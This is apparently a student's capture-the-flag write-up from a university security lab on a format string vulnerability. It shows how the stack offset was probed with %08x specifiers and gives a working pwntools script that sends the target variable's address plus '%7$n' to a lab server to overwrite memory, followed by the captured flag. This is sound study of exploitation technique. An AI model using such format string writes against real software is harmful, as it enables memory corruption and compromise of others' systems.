# Write to Memory

## Context

On this one the goal was to write on the memory, using the function printf which also allows us to write on variables using the format string %n. 

## How did I got the flag

After looking to the given file in C, I could understand that the server has a variable target, where its initialiazed as 0, and on the vuln() function is treated, where when is different to 0 gives us the flag.

The thing is, to write on the variable target, I needed to know the address of it. On the README of the lab was given the way to get the variable addres, which I used.

```python
elf = ELF("/home/gustavo17/Documents/Segurança de Software (VSDD)/LAB 7/03_write")
target_address = elf.symbols['target']
```
After having the addres, I had to know in which position of the stack the variable controled by us was being written. So also from the README, I used the same command to inspect the stack (AAAA.%08x.%08x.%08x.%08x.%08x.%08x.%08x.%08x.%08x.%08x), as the answear of it i got that it was being written as the 7th position of the stack. So right now I already had everything that I needed to write on the memory.

Used the following script in python to get the flag:

```python
from pwn import *

SERVER = "challenges.pedroadao.org"
PORT = 25193

s = remote(SERVER, PORT, timeout=9999) # Estabilish the connection.

elf = ELF("/home/gustavo17/Documents/Segurança de Software (VSDD)/LAB 7/03_write")
target_address = elf.symbols['target']

# Uso o p32() para inverter o endereço.
msg = p32(target_address) + b'%7$n'   # Little-endian Em x86 o byte menos siguinificativo vem primeiro, então o endereço fica invertido.

s.sendline(msg)
resposta = s.recvall()

print(resposta)
```

## Flag

SSof{You_can_write_wherever_you_Want} 